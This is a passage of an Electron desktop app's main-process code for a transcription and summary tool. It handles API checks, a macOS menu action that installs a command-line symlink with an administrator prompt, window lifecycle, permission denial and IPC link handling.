  if (!role) throw new Error(`ai:check: unknown API ${String(raw)}`);
  const requests: Record<ApiRole, () => Promise<unknown>> = {
    speech: () => transcribeApi(new Float32Array(SAMPLE_RATE), null),
    summary: () => runApi('Reply with the single word OK.', 'ping'),
  };
  try {
    await requests[role]();
    return null;
  } catch (error) {
    return messageOf(error);
  }
});

/**
 * macOS: links /usr/local/bin/magscribe to the script in the bundle (resources/bin, see forge.config.ts), the
 * way editors offer their command. The folder belongs to root, so macOS asks for the password; the path rides
 * in argv and `quoted form of` hands it to the shell, so no folder name is ever parsed as code.
 */
const installCommand = (): void => {
  const script = [
    'on run argv',
    'do shell script "mkdir -p /usr/local/bin && ln -sf " & quoted form of (item 1 of argv) & ' +
      '" /usr/local/bin/magscribe" with administrator privileges',
    'end run',
  ];
  const target = path.join(process.resourcesPath, 'bin', 'magscribe');
  execFile('/usr/bin/osascript', [...script.flatMap((line) => ['-e', line]), target], (error, _stdout, stderr) => {
    if (error && stderr.includes('(-128)')) return; // the password prompt was cancelled
    const message = error ? t().menu.installFailed(stderr.trim() || error.message) : t().menu.installed;
    void dialog.showMessageBox({ type: error ? 'error' : 'info', message });
  });
};

/** No menu bar anywhere but macOS, where the app menu and Edit carry Cmd+Q and Cmd+C/V for the text fields. */
const setMenu = (): void => {
  if (process.platform !== 'darwin') return Menu.setApplicationMenu(null);
  const appMenu: Electron.MenuItemConstructorOptions[] = [
    // A dev run has no bundle to link to.
    { label: t().menu.installCli, enabled: app.isPackaged, click: installCommand },
    { type: 'separator' },
    { role: 'hide' },
    { role: 'hideOthers' },
    { role: 'unhide' },
    { type: 'separator' },
    { role: 'quit' },
  ];
  Menu.setApplicationMenu(
    Menu.buildFromTemplate([{ role: 'appMenu', submenu: appMenu }, { role: 'editMenu' }, { role: 'windowMenu' }]),
  );
};

// This method will be called when Electron has finished
// initialization and is ready to create browser windows.
// Some APIs can only be used after this event occurs.
app.on('ready', () => {
  if (squirrel) return;
  // Until the window reports what it is set to, main speaks the system's language.
  setUiLang(systemLang());
  setMenu();
  // The app is dark unless told otherwise, and this is what the first frame is painted with: the renderer
  // re-asserts the saved choice a moment later, but by then the window must not have flashed white.
  nativeTheme.themeSource = 'dark';

  if (cli === 'help') return exitWith(0, process.stdout, USAGE);
  if (typeof cli === 'string') return exitWith(2, process.stderr, `${cli}\n${USAGE}`);

  // One window: a second start brings the first to the front (`second-instance` below). The command line takes no
  // lock and runs as many times at once as it is asked to.
  if (cli === null && !app.requestSingleInstanceLock()) {
    app.quit();
    return;
  }

  protocol.handle(APP_SCHEME, MAIN_WINDOW_VITE_DEV_SERVER_URL ? serveDev(MAIN_WINDOW_VITE_DEV_SERVER_URL) : serveBundle);
  // Electron grants a page the microphone, the camera, the location and the rest unless told otherwise; the window
  // needs none of them.
  session.defaultSession.setPermissionRequestHandler((_contents, _permission, callback) => callback(false));
  session.defaultSession.setPermissionCheckHandler(() => false);
  discardStaleTemp(EXPORT_PREFIX);
  discardStaleTemp(CLI_PREFIX);
  if (cli === null) return createWindow();
  startCli(cli);
});

// A second window start: the first one comes to the front.
app.on('second-instance', () => {
  if (mainWindow?.isMinimized()) mainWindow.restore();
  mainWindow?.focus();
});

// Whether the machine has an ffmpeg at all; the window asks once and offers the download page if it has not.
ipcMain.handle('ffmpeg:present', (): boolean => ffmpegBinary() !== null);

// The pages the app opens are constants (links.ts): the window names one, and no address it sends reaches shell.
ipcMain.on('link:open', (_event, id: unknown) => {
  if (typeof id === 'string' && Object.hasOwn(LINKS, id)) void shell.openExternal(LINKS[id as LinkId]);
});

const cleanup = (): void => {
  cancelFfmpeg(); // a conversion still running would outlive the window
  cancelEngines(); // and so would a claude run or an API request
  cancelPrepare(); // and a model download
  stopLocal();
  discardExport();
  releaseInhibitor(); // the pipe would do it anyway; this is the tidy way out
};

app.on('will-quit', cleanup);

// Quit when all windows are closed, except on macOS. There, it's common
// for applications and their menu bar to stay active until the user quits
// explicitly with Cmd + Q.
app.on('window-all-closed', () => {
  if (process.platform !== 'darwin') {
    app.quit();
  }
});

app.on('activate', () => {
  // On OS X it's common to re-create a window in the app when the
  // dock icon is clicked and there are no other windows open.
  if (BrowserWindow.getAllWindows().length === 0) {
    createWindow();
  }
});
